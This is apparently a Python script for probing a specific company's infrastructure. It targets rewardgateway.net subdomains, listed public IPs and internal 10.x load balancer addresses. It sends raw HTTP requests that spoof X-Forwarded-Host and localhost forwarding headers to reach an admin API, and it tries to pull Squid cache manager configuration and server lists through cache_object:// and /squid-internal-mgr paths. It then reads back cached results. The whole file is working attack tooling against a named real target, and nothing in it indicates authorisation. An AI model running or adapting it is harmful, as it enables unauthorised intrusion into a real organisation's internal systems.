import socket, time, json, os
from concurrent.futures import ThreadPoolExecutor

def raw(ip, port, payload, timeout=4, cap=6000):
    try:
        s = socket.create_connection((ip, port), 4)
        s.settimeout(timeout)
        s.sendall(payload)
        d = b''
        while len(d) < cap:
            try:
                c = s.recv(4096)
            except socket.timeout:
                break
            if not c:
                break
            d += c
        s.close()
        h, _, b = d.partition(b'\r\n\r\n')
        ls = h.split(b'\r\n')
        st = ls[0].decode('latin1', 'replace') if ls else ''
        hd = {}
        for l in ls[1:25]:
            ll = l.decode('latin1', 'replace')
            if ':' in ll:
                k, v = ll.split(':', 1)
                hd[k.strip().lower()] = v.strip()
        return st, hd, b
    except Exception as e:
        return 'ERR ' + repr(e)[:50], {}, b''

def geth(ip, host, path='/', extra=''):
    return ('GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n%sConnection: close\r\n\r\n' % (path, host, extra)).encode()

def brief(r):
    st, hd, b = r
    return '%s|xsq=%s|len=%d|B=%r' % (st[:22], (hd.get('x-squid-error') or '')[:18], len(b), b[:30])

SUB = ['api.rewardgateway.net', 'admin-api.rewardgateway.net', 'internal.rewardgateway.net',
       'retailmeta.rewardgateway.net', 'api.testing.aws.rewardgateway.net',
       'inbound.production.aws.rewardgateway.net']

print('== D other 3 GA IPs (threaded sweep, grouped) ==', flush=True)
def one(t):
    ip, h = t
    return ip, h, raw(ip, 80, geth(ip, h, '/'), timeout=4)
tasks = [(ip, h) for ip in ['15.197.228.68', '52.223.15.82', '3.33.145.221'] for h in SUB]
res = {}
with ThreadPoolExecutor(max_workers=12) as ex:
    for ip, h, r in ex.map(one, tasks):
        k = brief(r)
        res.setdefault(ip, {}).setdefault(k, []).append(h)
for ip in ['15.197.228.68', '52.223.15.82', '3.33.145.221']:
    for k, v in res.get(ip, {}).items():
        print('D', ip, k, '<<', ','.join(v)[:90], flush=True)

print('== E variants ==', flush=True)
VAR = [('http10_nohost', 'GET / HTTP/1.0\r\nConnection: close\r\n\r\n'),
       ('http11_nohost', 'GET / HTTP/1.1\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n'),
       ('xhf_admin', geth('3.33.252.102', 'api.rewardgateway.net', '/', 'X-Forwarded-Host: admin-api.rewardgateway.net\r\nX-Forwarded-For: 127.0.0.1\r\nX-Real-IP: 127.0.0.1\r\n').decode()),
       ('options', 'OPTIONS / HTTP/1.1\r\nHost: api.rewardgateway.net\r\nConnection: close\r\n\r\n')]
for n, pl in VAR:
    r = raw('3.33.252.102', 80, pl.encode(), timeout=5)
    print('E', n, brief(r)[:130], flush=True)

print('== F transparent squid manager via intercepted path ==', flush=True)
F = [('path_info_h_ip', geth('3.33.252.102', '3.33.252.102', '/squid-internal-mgr/info')),
     ('path_info_h_api', geth('3.33.252.102', 'api.rewardgateway.net', '/squid-internal-mgr/info')),
     ('path_info_h_local', geth('3.33.252.102', 'localhost', '/squid-internal-mgr/info')),
     ('path_conf_h_local', geth('3.33.252.102', 'localhost', '/squid-internal-mgr/config')),
     ('co_info', b'GET cache_object://localhost/info HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n'),
     ('co_conf', b'GET cache_object://localhost/config HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n')]
for n, pl in F:
    r = raw('3.33.252.102', 80, pl, timeout=5)
    print('F', n, brief(r)[:140], flush=True)

print('== G NLB squid manager config on 3 IPs ==', flush=True)
G = [('co_conf', 'GET cache_object://localhost/config HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/7.88\r\nConnection: close\r\n\r\n'),
     ('path_conf', 'GET /squid-internal-mgr/config HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: curl/7.88\r\nConnection: close\r\n\r\n'),
     ('co_srvs', 'GET cache_object://localhost/server_list HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/7.88\r\nConnection: close\r\n\r\n')]
def g_one(t):
    ip, n, tmpl = t
    return ip, n, raw(ip, 80, tmpl.replace('{ip}', ip).encode(), timeout=5)
gt = [(ip, n, t) for ip in ['10.31.169.148', '10.31.221.97', '10.31.242.36'] for n, t in G]
with ThreadPoolExecutor(max_workers=9) as ex:
    for ip, n, r in ex.map(g_one, gt):
        print('G', ip, n, brief(r)[:130], flush=True)

print('== H cached manager JSON ==', flush=True)
try:
    d = json.load(open('/tmp/i26167_sq3.json'))
    P = d.get('P', d)
    for k in ['mgr_config', 'mgr_server_list', 'mgr_peer_select', 'mgr_log']:
        e = P.get(k)
        if e:
            t = (e.get('txt', '') or '').replace('\r', '').replace('\n', ' | ')
            print('H', k, 'len', e.get('len'), t[:420], flush=True)
    t = open('/tmp/i26167_sq3.json', 'rb').read().decode('latin1')
    print('H has_cache_peer', 'cache_peer' in t, 'http_access', 'http_access' in t, flush=True)
except Exception as e:
    print('H c3err', repr(e)[:70], flush=True)
try:
    for fn in ['i26167_sq2.json', 'i26167_sq5.json']:
        t = open('/tmp/' + fn, 'rb').read().decode('latin1')
        print('H', fn, 'cache_peer', 'cache_peer' in t, 'http_access', 'http_access' in t, 'len', len(t), flush=True)
except Exception as e:
    print('H err2', repr(e)[:60], flush=True)
print('END', flush=True)
